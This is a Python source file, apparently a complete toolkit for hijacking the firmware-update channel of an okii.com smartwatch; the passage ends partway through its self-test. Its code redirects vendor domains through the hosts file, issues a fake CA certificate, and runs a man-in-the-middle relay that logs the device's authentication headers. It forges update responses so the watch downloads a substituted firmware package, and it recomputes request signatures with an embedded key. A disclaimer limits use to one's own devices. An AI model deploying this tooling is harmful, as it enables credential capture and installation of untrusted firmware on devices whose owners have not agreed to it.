#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ota_push.py — EasyMo OTA 劫持推送套件
====================================================================
结合两类实证知识:
  A. 劫持接入端 (2026-12-12): hosts 劫持 + 单张自签证书(CN=目标域名, CA:TRUE)
     + 443/80 双监听 + SNI 嗅探 + relay MITM 抓包 + 端口占用处理 + KP01 资源包
  B. 固件 OTA 逆向 (2026-12-08):
     版本检查 POST /smartwatch/version/v2/4GWatch (gzip JSON)
       -> 响应 code=="000001" + data.filePath/version/buildTime/size/...
     下载地址字段 filePath; OTA 包为 "OTA\\0" 容器;
     三重校验 checkXor/checkSum/checkCrc32 (body = [tbl_len:])
     签名 Eebbk-Sign = md5("http://" + host[:port] + path + body + key)

模式:
  serve   劫持版本接口 -> 返回伪造"有新版本" JSON -> 下发我们自己的 OTA 包
  relay   MITM 抓包转发真实上游 (抓 Eebbk-Key-Id / Eebbk-Sign / Base-Request-Param)
  sign    按固件算法计算 Eebbk-Sign
  selftest 离线端到端自测 (无需真机/无需管理员)

用法示例:
  python ota_push.py serve --pkg patched.ota --version auto --hotspot-ip 192.168.137.1
  python ota_push.py relay --hotspot-ip 192.168.137.1
  python ota_push.py sign --host watch.okii.com --path /smartwatch/version/v2/4GWatch \
         --body-file req.gz --key EebbkKf1Watch
  python ota_push.py selftest

合规: 仅用于自有设备的固件研究。不用于伪造他人设备或攻击厂商服务器。
"""
import argparse
import atexit
import datetime
import gzip
import hashlib
import json
import os
import re
import select
import socket
import socketserver
import ssl
import struct
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

import ota_pkg  # noqa: E402
import kp01     # noqa: E402

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

if getattr(sys, "frozen", False):
    APP_DIR = Path(sys.executable).resolve().parent
else:
    APP_DIR = HERE
LOG_DIR = APP_DIR / "logs"
LOG_DIR.mkdir(exist_ok=True)

# 固件域名表(USR_IMG 字符串提取)
OTA_DOMAINS = [
    "watch.okii.com", "api.watch.okii.com", "static.watch.okii.com",
    "api-module.okii.com", "watch-module.okii.com", "store.watch.okii.com",
    "theme.watch.okii.com", "gw.im.okii.com", "api-oz.okii.com",
]
DEFAULT_CN = "watch.okii.com"
DEFAULT_PKG_NAME = "pkg.ota"
DEFAULT_SERVE_PATH = "/ota/pkg.ota"


def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    try:
        print(line, flush=True)
    except UnicodeEncodeError:
        try:
            sys.stdout.buffer.write((line + "\n").encode("utf-8", "replace"))
            sys.stdout.buffer.flush()
        except Exception:
            pass
    try:
        with open(LOG_DIR / "hijack.log", "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except OSError:
        pass


# ---------------------------------------------------------------- hosts
def hosts_path(custom=None) -> Path:
    if custom:
        return Path(custom)
    if os.name == "nt":
        return Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32/drivers/etc/hosts"
    return Path("/etc/hosts")


def _is_admin() -> bool:
    if os.name == "nt":
        try:
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            return False
    return os.geteuid() == 0


def apply_hosts(ip: str, domains, hosts_file=None) -> bool:
    hp = hosts_path(hosts_file)
    try:
        lines = hp.read_text(encoding="utf-8", errors="ignore").splitlines()
    except OSError as e:
        log(f"读取 hosts 失败: {e}")
        return False
    # 首次修改前备份原始 hosts
    bak = LOG_DIR / "hosts_backup.txt"
    if not bak.exists():
        try:
            bak.write_text("\n".join(lines) + "\n", encoding="utf-8")
        except OSError:
            pass
    dset = {d.lower() for d in domains}
    kept = [ln for ln in lines
            if not (len(ln.split()) >= 2 and ln.split()[1].lower() in dset)]
    for d in domains:
        kept.append(f"{ip}\t{d}")
    try:
        hp.write_text("\n".join(kept) + "\n", encoding="utf-8")
    except OSError as e:
        log(f"写入 hosts 失败(需要管理员权限): {e}")
        return False
    log(f"已写入 hosts: {len(domains)} 个域名 -> {ip}")
    return True


def clear_hosts(domains, hosts_file=None):
    hp = hosts_path(hosts_file)
    try:
        lines = hp.read_text(encoding="utf-8", errors="ignore").splitlines()
        dset = {d.lower() for d in domains}
        kept = [ln for ln in lines
                if not (len(ln.split()) >= 2 and ln.split()[1].lower() in dset)]
        hp.write_text("\n".join(kept) + "\n", encoding="utf-8")
        log("已清理 hosts 映射")
    except OSError as e:
        log(f"清理 hosts 失败: {e}")


# ---------------------------------------------------------------- 证书
def make_self_signed(out_dir: Path, cn: str = DEFAULT_CN, force: bool = False):
    """生成单张自签证书 (CN=目标域名, SAN=全部 OTA 域名, CA:TRUE)。"""
    crt, key = out_dir / "hijack.crt", out_dir / "hijack.key"
    if crt.exists() and key.exists() and not force:
        return crt, key
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID

    k = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, cn)])
    sans = [cn] + [d for d in OTA_DOMAINS if d != cn]
    san = x509.SubjectAlternativeName([x509.DNSName(d) for d in sans])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (x509.CertificateBuilder()
            .subject_name(name).issuer_name(name)
            .public_key(k.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - datetime.timedelta(days=1))
            .not_valid_after(now + datetime.timedelta(days=3650))
            .add_extension(san, critical=False)
            .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
            .sign(k, hashes.SHA256()))
    crt.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    key.write_bytes(k.private_bytes(serialization.Encoding.PEM,
                                    serialization.PrivateFormat.PKCS8,
                                    serialization.NoEncryption()))
    log(f"已生成自签证书: {crt}  CN={cn} (CA:TRUE, SAN={len(sans)}个域名)")
    return crt, key


# ---------------------------------------------------------------- 端口辅助
def _port_pids(port: int):
    try:
        if os.name == "nt":
            out = os.popen("netstat -ano -p TCP").read()
            pids = []
            for line in out.splitlines():
                parts = line.split()
                if (len(parts) >= 5 and parts[-2] == "LISTENING"
                        and parts[1].rsplit(":", 1)[-1] == str(port) and parts[-1].isdigit()):
                    if parts[-1] not in pids:
                        pids.append(parts[-1])
            return pids
        out = os.popen("ss -ltnp 2>/dev/null").read()
        return re.findall(rf":{port}\b.*?pid=(\d+)", out)
    except Exception:
        return []


def fix_port(port: int):
    """[破坏性] 结束占用进程 + (Windows) 重置 WinNAT; 仅 --fix-port 时调用。"""
    for pid in _port_pids(port):
        try:
            if os.name == "nt":
                name = os.popen(f'tasklist /FI "PID eq {pid}" /FO CSV /NH').read()
                if "System" in name or "svchost" in name:
                    log(f"端口 {port} 被系统进程占用, 跳过: {name.strip()}")
                    continue
                os.system(f"taskkill /PID {pid} /F >nul 2>&1")
                log(f"已结束占用端口 {port} 的进程 {pid}")
        except Exception:
            pass
    if os.name == "nt":
        ok1 = os.system("net stop winnat >nul 2>&1") == 0
        ok2 = os.system("net start winnat >nul 2>&1") == 0
        log("WinNAT 已重置" if (ok1 and ok2) else "WinNAT 重置失败(可能非管理员)")


def can_bind(ip: str, port: int) -> bool:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind((ip, port))
        return True
    except OSError as e:
        log(f"绑定 {ip}:{port} 失败: {e}")
        return False
    finally:
        s.close()


# ---------------------------------------------------------------- SNI
def peek_sni(conn) -> str:
    """从 TLS ClientHello 解析 SNI (MSG_PEEK 不消费数据); 已修正 name_type 偏移。"""
    try:
        data = conn.recv(4096, socket.MSG_PEEK)
    except Exception:
        return ""
    if not data:
        return ""
    try:
        pos = 43
        sid_len = data[pos]
        pos += 1 + sid_len
        cs_len = int.from_bytes(data[pos:pos + 2], "big")
        pos += 2 + cs_len
        cm_len = data[pos]
        pos += 1 + cm_len
        ext_end = int.from_bytes(data[pos:pos + 2], "big") + pos + 2
        pos += 2
        while pos < ext_end and pos + 4 <= len(data):
            etype = int.from_bytes(data[pos:pos + 2], "big")
            elen = int.from_bytes(data[pos + 2:pos + 4], "big")
            pos += 4
            if etype == 0:
                base = pos + 3  # list_len(2) + name_type(1)
                nlen = int.from_bytes(data[base:base + 2], "big")
                return data[base + 2:base + 2 + nlen].decode("ascii", "replace")
            pos += elen
    except Exception:
        pass
    return ""


# ---------------------------------------------------------------- OTA 协议工具
REPORT_PATH_HINTS = ("reportwatchcheckinfo",)
VERSION_PATH_HINTS = ("4gwatch", "/smartwatch/version", "checkupdate", "check_update", "/version/")


def is_download_path(path: str, serve_path: str) -> bool:
    p = path.split("?")[0]
    return p == serve_path or p.startswith("/ota/")


def is_version_path(path: str) -> bool:
    p = path.lower()
    if any(h in p for h in REPORT_PATH_HINTS):
        return False
    return any(h in p for h in VERSION_PATH_HINTS)


def bump_version(v: str) -> str:
    """把版本号最后一个数字段 +1, 例如 6.1.8 -> 6.1.9; 无数字 -> 6.1.9。"""
    v = (v or "").strip()
    nums = re.findall(r"\d+", v)
    if not nums:
        return "6.1.9"
    last = nums[-1]
    idx = v.rfind(last)
    return v[:idx] + str(int(last) + 1) + v[idx + len(last):]


def eebbk_sign(host: str, path: str, body: bytes, key: str, port: int = 443) -> str:
    """固件 http_watch_create_xtc_sign 算法:
    md5("http://" + host + (port==80 ? "" : ":"+port) + path + body + key) -> 32 hex
    """
    authority = host if port == 80 else f"{host}:{port}"
    raw = b"http://" + authority.encode() + path.encode() + body + key.encode()
    return hashlib.md5(raw).hexdigest()


def extract_credentials(raw: bytes):
    """从明文 HTTP 请求中抽取 OTA 鉴权头/请求体字段。"""
    out = {}
    if not raw:
        return out
    head, _, body = raw.partition(b"\r\n\r\n")
    text = head.decode("latin-1", "replace")
    for ln in text.splitlines()[1:]:
        if ":" not in ln:
            continue
        k, v = ln.split(":", 1)
        kl = k.strip().lower()
        if kl in ("eebbk-key-id", "eebbk-sign", "base-request-param", "content-encoding"):
            out[kl] = v.strip()
    # 请求体可能是 gzip JSON
    decoded = body
    if "gzip" in out.get("content-encoding", "").lower():
        try:
            decoded = gzip.decompress(body)
        except Exception:
            pass
    try:
        j = json.loads(decoded.decode("utf-8", "replace"))
        if isinstance(j, dict):
            out["body"] = j
    except Exception:
        pass
    if out:
        try:
            with open(LOG_DIR / "captured_creds.jsonl", "a", encoding="utf-8") as f:
                f.write(json.dumps({"time": time.strftime("%Y-%m-%d %H:%M:%S"), **out},
                                   ensure_ascii=False) + "\n")
        except OSError:
            pass
    return out


# ---------------------------------------------------------------- 状态
class PushState:
    def __init__(self, pkg_bytes: bytes, version: str, buildtime: str,
                 hotspot_ip: str, http_port: int, https_port: int,
                 serve_path: str, file_scheme: str = "http",
                 public_url: str = "", fixed_version: bool = False):
        self.pkg_bytes = pkg_bytes
        self.version = version            # "auto" 或显式
        self.fixed_version = fixed_version or version != "auto"
        self.buildtime = buildtime or str(int(time.time()))
        self.hotspot_ip = hotspot_ip
        self.http_port = http_port
        self.https_port = https_port
        self.serve_path = serve_path
        self.file_scheme = file_scheme
        self.public_url = public_url
        self.last_device = {}

    def download_url(self) -> str:
        if self.public_url:
            return self.public_url
        if self.file_scheme == "https":
            port = "" if self.https_port == 443 else f":{self.https_port}"
            return f"https://{self.hotspot_ip}{port}{self.serve_path}"
        port = "" if self.http_port == 80 else f":{self.http_port}"
        return f"http://{self.hotspot_ip}{port}{self.serve_path}"

    def resolve_version(self) -> str:
        if self.fixed_version:
            return self.version
        return bump_version(self.last_device.get("version", ""))

    def version_json(self) -> dict:
        ver = self.resolve_version()
        return {
            "code": "000001",
            "desc": "success",
            "data": {
                "filePath": self.download_url(),
                "version": ver,
                "size": len(self.pkg_bytes),
                "minPower": 20,
                "isAuthorized": 1,
                "deadline": 0,
                "type": 1,
                "isVisible": 1,
                "buildTime": self.buildtime,
                "downChannel": "official",
                "period": {"s": 0, "e": 0},
                "releaseNote": {"title": "OTA", "release": []},
            },
            "tips": None,
        }


# ---------------------------------------------------------------- HTTP handler
class PushHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "EasyMoOtaPush/2.0"

    def log_message(self, fmt, *args):
        pass

    def _read_body(self) -> bytes:
        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            n = 0
        return self.rfile.read(n) if n > 0 else b""

    def _send(self, code, body: bytes, ctype="application/json; charset=utf-8", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        if extra:
            for k, v in extra.items():
                self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            try:
                self.wfile.write(body)
            except Exception:
                pass

    def _record(self, rec):
        try:
            with open(LOG_DIR / "requests.jsonl", "a", encoding="utf-8") as f:
                f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        except OSError:
            pass
        try:
            with open(LOG_DIR / "ota_hits.log", "a", encoding="utf-8") as f:
                f.write("=" * 72 + "\n")
                f.write(json.dumps(rec, ensure_ascii=False, indent=2) + "\n")
        except OSError:
            pass

    def do_POST(self):
        self._handle("POST")

    def do_GET(self):
        self._handle("GET")

    def do_HEAD(self):
        self._handle("HEAD")

    def _handle(self, method):
        st: PushState = self.server.state
        path = self.path.split("?")[0]
        body = self._read_body() if method in ("POST", "PUT") else b""
        host = self.headers.get("Host", "")
        rec = {
            "time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "method": method, "host": host, "path": self.path,
            "headers": dict(self.headers), "body_len": len(body),
            "remote": self.client_address[0] if self.client_address else "",
        }
        # gzip 解码请求体用于分析
        plain = body
        if "gzip" in (self.headers.get("Content-Encoding", "") or "").lower() and body:
            try:
                plain = gzip.decompress(body)
            except Exception:
                pass
        log(f"{method} {host}{path}  ({len(body)}B)")

        if is_download_path(path, st.serve_path):
            self._serve_pkg(st, rec, method)
            return

        if any(h in path.lower() for h in REPORT_PATH_HINTS):
            payload = json.dumps({"code": "000001", "desc": "success", "data": {}}).encode()
            self._send(200, payload)
            rec["response"] = "<report ok>"; self._record(rec)
            return

        if is_version_path(path):
            dev = {}
            try:
                j = json.loads(plain.decode("utf-8", "replace"))
                if isinstance(j, dict):
                    dev = j
            except Exception:
                pass
            st.last_device = dev
            rec["device"] = dev
            # 抽凭据(若设备带 Eebbk 头)
            creds = {}
            for k in ("Eebbk-Key-Id", "Eebbk-Sign", "Base-Request-Param"):
                if k in self.headers:
                    creds[k.lower()] = self.headers.get(k)
            if creds:
                rec["creds"] = creds
                try:
                    with open(LOG_DIR / "captured_creds.jsonl", "a", encoding="utf-8") as f:
                        f.write(json.dumps({"time": rec["time"], **creds, "body": dev},
                                           ensure_ascii=False) + "\n")
                except OSError:
                    pass
            payload = json.dumps(st.version_json(), ensure_ascii=False).encode("utf-8")
            extra = None
            if "gzip" in (self.headers.get("Accept-Encoding", "") or "").lower():
                payload = gzip.compress(payload)
                extra = {"Content-Encoding": "gzip"}
            log(f"  -> 伪造版本 v{st.resolve_version()} filePath={st.download_url()} "
                f"(设备上报 model={dev.get('model','?')} version={dev.get('version','?')})")
            self._send(200, payload, extra=extra)
            rec["response"] = f"<version json v{st.resolve_version()}>"
            self._record(rec)
            return

        self._send(404, b'{"code":"404","desc":"not handled by ota_push"}')
        rec["response"] = "<404>"
        self._record(rec)

    def _serve_pkg(self, st: PushState, rec, method):
        data = st.pkg_bytes
        total = len(data)
        rng = self.headers.get("Range")
        start, end = 0, total - 1
        partial = False
        if rng and rng.startswith("bytes="):
            try:
                s, _, e = rng[6:].partition("-")
                start = int(s) if s else 0
                end = int(e) if e else total - 1
                if start < 0 or start >= total:
                    raise ValueError
                end = min(end, total - 1)
                partial = True
            except Exception:
                self._send(416, b"", extra={"Content-Range": f"bytes */{total}"})
                return
        chunk = data[start:end + 1]
        log(f"  -> 下发 OTA 包 {len(chunk):,}/{total:,} B"
            + (f" (Range {start}-{end})" if partial else ""))
        code = 206 if partial else 200
        extra = {"Accept-Ranges": "bytes",
                 "Content-Disposition": f'attachment; filename="{Path(st.serve_path).name}"'}
        if partial:
            extra["Content-Range"] = f"bytes {start}-{end}/{total}"
        self.send_response(code)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(chunk)))
        for k, v in extra.items():
            self.send_header(k, v)
        self.send_header("Connection", "close")
        self.end_headers()
        if method != "HEAD":
            try:
                self.wfile.write(chunk)
            except Exception:
                pass
        rec["response"] = f"<pkg {len(chunk)}B>"
        self._record(rec)


# ---------------------------------------------------------------- relay
def _read_http_message(fp) -> bytes:
    line = fp.readline(65536)
    if not line:
        return b""
    head = [line]
    while True:
        ln = fp.readline(65536)
        if not ln or ln in (b"\r\n", b"\n"):
            head.append(ln)
            break
        head.append(ln)
        if len(b"".join(head)) > 1024 * 1024:
            break
    header = b"".join(head)
    htext = header.decode("latin-1", "replace")
    clen, chunked = 0, False
    for ln in htext.splitlines()[1:]:
        low = ln.lower()
        if low.startswith("content-length:"):
            try:
                clen = int(ln.split(":", 1)[1].strip())
            except ValueError:
                clen = 0
        if low.startswith("transfer-encoding:") and "chunked" in low:
            chunked = True
    body = b""
    if chunked:
        while True:
            szline = fp.readline(65536)
            try:
                sz = int(szline.strip().split(b";")[0], 16)
            except Exception:
                break
            if sz == 0:
                fp.readline()
                break
            body += fp.read(sz)
            fp.read(2)
    elif clen > 0:
        body = fp.read(clen)
    return header + body


def _save_capture(tag: str, raw: bytes):
    if not raw:
        return
    try:
        with open(LOG_DIR / "relay_capture.log", "ab") as f:
            f.write(f"\n===== {tag} {time.strftime('%Y-%m-%d %H:%M:%S')} =====\n".encode())
            f.write(raw)
            if not raw.endswith(b"\n"):
                f.write(b"\n")
    except OSError:
        pass
    if tag.startswith("REQ"):
        extract_credentials(raw)
    preview = raw[:160].decode("latin-1", "replace").replace("\r", " ").replace("\n", " ")
    log(f"  [{tag}] {len(raw)}B: {preview}")


def _relay_mitm(client, ssl_ctx, upstream_addr, sni):
    try:
        tls = ssl_ctx.wrap_socket(client, server_side=True)
    except Exception as e:
        log(f"  [relay] 客户端 TLS 握手失败(设备可能校验证书): {e}")
        try:
            client.close()
        except Exception:
            pass
        return
    try:
        tls.settimeout(15)
        req = _read_http_message(tls.makefile("rb"))
        if not req:
            return
        _save_capture("REQ(HTTPS)", req)
        raw = socket.create_connection(upstream_addr, timeout=15)
        uctx = ssl.create_default_context()
        up = uctx.wrap_socket(raw, server_hostname=sni)
        up.sendall(req)
        up.settimeout(15)
        resp = _read_http_message(up.makefile("rb"))
        _save_capture("RESP(HTTPS)", resp)
        tls.sendall(resp)
        try:
            up.close()
        except Exception:
            pass
    except Exception as e:
        log(f"  [relay] 转发失败: {e}")
    finally:
        try:
            tls.close()
        except Exception:
            pass


def _relay_passthrough(client, upstream_addr):
    try:
        up = socket.create_connection(upstream_addr, timeout=15)
    except Exception as e:
        log(f"  [passthrough] 连接上游失败: {e}")
        return
    log(f"  [passthrough] -> {upstream_addr[0]}:{upstream_addr[1]}")
    try:
        socks = [client, up]
        while True:
            r, _, _ = select.select(socks, [], [], 30)
            if not r:
                break
            for s in r:
                data = s.recv(65536)
                if not data:
                    return
                (up if s is client else client).sendall(data)
    except Exception:
        pass
    finally:
        for s in (client, up):
            try:
                s.close()
            except Exception:
                pass


class PlainRelayHandler(BaseHTTPRequestHandler):
    """80 明文 relay: 记录明文请求后原样转发上游。"""
    protocol_version = "HTTP/1.1"
    upstream_map = {}
    upstream_port = 80

    def log_message(self, fmt, *args):
        pass

    def _relay(self, method):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n > 0 else b""
        host = self.headers.get("Host", "")
        domain = host.split(":")[0].lower()
        req_line = f"{method} {self.path} {self.request_version}\r\n"
        hdrs = "".join(f"{k}: {v}\r\n" for k, v in self.headers.items())
        raw = (req_line + hdrs + "\r\n").encode("latin-1", "replace") + body
        _save_capture("REQ(HTTP)", raw)
        addr = self.upstream_map.get(domain)
        if not addr and self.upstream_map:
            addr = next(iter(self.upstream_map.values()))
        if not addr:
            self.send_error(502, "no upstream")
            return
        ip, port = addr[0], self.upstream_port
        log(f"  [80 relay] {domain or host} -> {ip}:{port}")
        try:
            up = socket.create_connection((ip, port), timeout=15)
            up.sendall(raw)
            up.settimeout(15)
            resp = _read_http_message(up.makefile("rb"))
            _save_capture("RESP(HTTP)", resp)
            up.close()
            if not resp:
                self.send_error(502, "empty upstream resp")
                return
            head, _, rest = resp.partition(b"\r\n\r\n")
            lines = head.split(b"\r\n")
            parts = lines[0].decode("latin-1", "replace").split(" ", 2)
            code = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 200
            self.send_response_only(code, parts[2] if len(parts) > 2 else "")
            for ln in lines[1:]:
                low = ln.lower()
                if low.startswith(b"transfer-encoding:") or low.startswith(b"connection:"):
                    continue
                k, _, v = ln.partition(b":")
                self.send_header(k.decode("latin-1"), v.decode("latin-1").strip())
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(rest)
        except Exception as e:
            log(f"  [80 relay] 失败: {e}")
            try:
                self.send_error(502, "relay failed")
            except Exception:
                pass

    def do_GET(self):
        self._relay("GET")

    def do_POST(self):
        self._relay("POST")

    def do_HEAD(self):
        self._relay("HEAD")


class InterceptHandler(socketserver.BaseRequestHandler):
    def handle(self):
        sni = peek_sni(self.request)
        if sni:
            log(f"[443] SNI={sni}")
        srv = self.server
        if srv.relay_mode and sni and srv.upstream_map:
            addr = srv.upstream_map.get(sni) or next(iter(srv.upstream_map.values()))
            if srv.passthrough:
                _relay_passthrough(self.request, addr)
            else:
                _relay_mitm(self.request, srv.ssl_ctx, addr, sni)
            return
        # 本地下发: TLS 握手后复用 PushHandler
        try:
            conn = srv.ssl_ctx.wrap_socket(self.request, server_side=True)
        except Exception as e:
            log(f"[443] 本地 TLS 握手失败: {e}")
            try:
                self.request.close()
            except Exception:
                pass
            return
        try:
            PushHandler(conn, self.client_address, srv)
        except Exception as e:
            log(f"[443] 处理异常: {e}")
        finally:
            try:
                conn.close()
            except Exception:
                pass


class InterceptServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, addr, ssl_ctx, state, relay_mode=False,
                 upstream_map=None, passthrough=False):
        self.ssl_ctx = ssl_ctx
        self.state = state
        self.relay_mode = relay_mode
        self.upstream_map = upstream_map or {}
        self.passthrough = passthrough
        super().__init__(addr, InterceptHandler)


# ---------------------------------------------------------------- selftest
def _make_test_pkg() -> bytes:
    """生成一个结构合法的最小 OTA\\0 包(仅用于自测)。"""
    tbl_len = 0x100
    body = (b"EasyMo-OTA-selftest-body-" * 300)
    total = tbl_len + len(body)
    d = bytearray(total)
    d[0:4] = b"OTA\x00"
    struct.pack_into("<I", d, 0x04, 1)          # ver=1
    struct.pack_into("<I", d, 0x08, 1700000000) # src_ts
    struct.pack_into("<I", d, 0x14, len(body))
    struct.pack_into("<I", d, 0x18, 1800000000) # dst_ts
    struct.pack_into("<I", d, 0x90, tbl_len)
    struct.pack_into("<I", d, 0x94, tbl_len)
    d[tbl_len:] = body
    return ota_pkg.fix_bytes(bytes(d))


class _DummyHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def selftest():
    """离线端到端: 起 443/80 服务 -> 模拟手表 TLS 版本检查 -> 下载包 -> 校验。"""
    import tempfile
    ok_all = True

    def check(name, cond, detail=""):
        nonlocal ok_all
        print(f"  [{'PASS' if cond else 'FAIL'}] {name}  {detail}")
        ok_all = ok_all and bool(cond)

    print("== 1. OTA 包三重校验 ==")
    pkg = _make_test_pkg()
    rep = ota_pkg.verify_bytes(pkg)
    check("合成包 verify", rep["ok"], f"size={len(pkg)}")
    bad = bytearray(pkg); bad[-1] ^= 0xFF
    check("改 1 字节后 verify 失败", not ota_pkg.verify_bytes(bytes(bad))["ok"])
    fixed = ota_pkg.fix_bytes(bytes(bad))
    check("fix 后 verify 通过", ota_pkg.verify_bytes(fixed)["ok"])
    check("fix 不改变 body", fixed[0x100:] == bytes(bad[0x100:]))

    print("== 2. SNI 解析 ==")
    # 构造一个最小 ClientHello 带 SNI
    def make_client_hello(host):
        sni_name = host.encode()
        sni_ext_data = struct.pack(">HBH", len(sni_name) + 3, 0, len(sni_name)) + sni_name
        sni_ext = struct.pack(">HH", 0, len(sni_ext_data)) + sni_ext_data
        exts = sni_ext
        body = (b"\x03\x03" + b"\x11" * 32 + b"\x00" +
                struct.pack(">H", 2) + b"\x00\x2f" +
                b"\x01\x00" +
                struct.pack(">H", len(exts)) + exts)
        hs = b"\x01" + len(body).to_bytes(3, "big") + body
        return b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs
    hello = make_client_hello("watch.okii.com")
    s1, s2 = socket.socketpair()
    try:
        s1.sendall(hello)
        got = peek_sni(s2)
    finally:
        s1.close(); s2.close()
    check("peek_sni", got == "watch.okii.com", repr(got))

    print("== 3. KP01 容器 ==")
    cert_b = b"-----BEGIN CERTIFICATE-----\nFAKE\n-----END CERTIFICATE-----\n"
    key_b = b"-----BEGIN PRIVATE KEY-----\nFAKEKEY\n-----END PRIVATE KEY-----\n"
    apk_b = b"PK\x03\x04fake-apk-bytes"
    blob = kp01.pack([("CERT", cert_b), ("KEYD", key_b), ("RPKD", apk_b)])
    ver, items = kp01.unpack(blob)
    d = dict(items)
    check("KP01 往返", ver == 3 and d.get("CERT") == cert_b and d.get("KEYD") == key_b and d.get("RPKD") == apk_b,
          f"{len(blob)}B")
    # 与已有 KP01 资源包做兼容性验证(若存在)
    rp_dir = Path("/workspace/kp01_samples/unpacked")
    if (rp_dir / "server.crt").exists():
        reb = kp01.pack([("CERT", (rp_dir / "server.crt").read_bytes()),
                         ("KEYD", (rp_dir / "server.key").read_bytes()),
                         ("RPKD", (rp_dir / "app.apk").read_bytes())])
        _, it3 = kp01.unpack(reb)
        d3 = dict(it3)
        check("KP01 与已有资源包兼容",
              d3.get("CERT") == (rp_dir / "server.crt").read_bytes(),
              f"{len(reb)}B")

    print("== 4. Eebbk-Sign ==")
    sig = eebbk_sign("watch.okii.com", "/smartwatch/version/v2/4GWatch",
                     b'{"model":"ANTISW3","version":"6.1.8","buildTime":"1700000000"}',
                     "EebbkKf1Watch", 443)
    check("sign 32 hex", len(sig) == 32 and all(c in "0123456789abcdef" for c in sig), sig)
    sig80 = eebbk_sign("watch.okii.com", "/x", b"", "K", 80)
    expect80 = hashlib.md5(b"http://watch.okii.com/xK").hexdigest()
    check("sign port=80 不带端口", sig80 == expect80)

    print("== 5. 端到端 hijack 服务 (本机 TLS + HTTP) ==")
    tmp = Path(tempfile.mkdtemp(prefix="ota_push_selftest_"))
    crt, key = make_self_signed(tmp, DEFAULT_CN, force=True)
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ssl_ctx.load_cert_chain(str(crt), str(key))

    # 随机端口起 HTTP 80替代 与 HTTPS 443替代
    state = PushState(pkg, "auto", "1800000000", "127.0.0.1", 0, 0,
                      "/ota/pkg.ota", file_scheme="http")

    # 先占 0 端口拿下实际端口
    hsrv = _DummyHTTPServer(("127.0.0.1", 0), PushHandler)
    hsrv.state = state
    http_port = hsrv.server_address[1]
    state.http_port = http_port

    isrv = InterceptServer(("127.0.0.1", 0), ssl_ctx, state, relay_mode=False)
    https_port = isrv.server_address[1]
    state.https_port = https_port

    threading.Thread(target=hsrv.serve_forever, daemon=True).start()
    threading.Thread(target=isrv.serve_forever, daemon=True).start()
    try:
        # 模拟手表: TLS 连 443替代, SNI watch.okii.com, gzip JSON POST
        req_body = gzip.compress(json.dumps(
            {"model": "ANTISW3", "version": "6.1.8", "buildTime": "1700000000"}).encode())
        ctx = ssl._create_unverified_context()
        raw = socket.create_connection(("127.0.0.1", https_port), timeout=5)
        tls = ctx.wrap_socket(raw, server_hostname="watch.okii.com")
        tls.sendall(
            b"POST /smartwatch/version/v2/4GWatch HTTP/1.1\r\n"
            b"Host: watch.okii.com\r\nContent-Type: application/json\r\n"
            b"Content-Encoding: gzip\r\nAccept-Encoding: gzip\r\n"
            b"Content-Length: " + str(len(req_body)).encode() + b"\r\n\r\n" + req_body)
        resp = _read_http_message(tls.makefile("rb"))
        tls.close()
        head, _, rbody = resp.partition(b"\r\n\r\n")
        if b"Content-Encoding: gzip" in head or b"content-encoding: gzip" in head:
            rbody = gzip.decompress(rbody)
        rj = json.loads(rbody.decode())
        check("版本检查 code=000001", rj.get("code") == "000001", str(rj.get("code")))
        check("自动递增版本 6.1.8->6.1.9", rj["data"]["version"] == "6.1.9", rj["data"]["version"])
        fp = rj["data"]["filePath"]
        check("filePath 指向本机", fp.startswith(f"http://127.0.0.1:{http_port}/ota/"), fp)
        check("size 等于包长", rj["data"]["size"] == len(pkg), str(rj["data"]["size"]))

        # 走 HTTP 下载包
        from urllib.parse import urlparse
        u = urlparse(fp)
        raw2 = socket.create_connection(("127.0.0.1", u.port), timeout=5)
        raw2.sendall(f"GET {u.path} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n".encode())
        resp2 = _read_http_message(raw2.makefile("rb"))
        raw2.close()
        h2, _, body2 = resp2.partition(b"\r\n\r\n")
        check("下载字节一致", body2 == pkg, f"{len(body2)}B")
        check("下载内容通过三重校验", ota_pkg.verify_bytes(body2)["ok"])

        # Range 请求
        raw3 = socket.create_connection(("127.0.0.1", u.port), timeout=5)
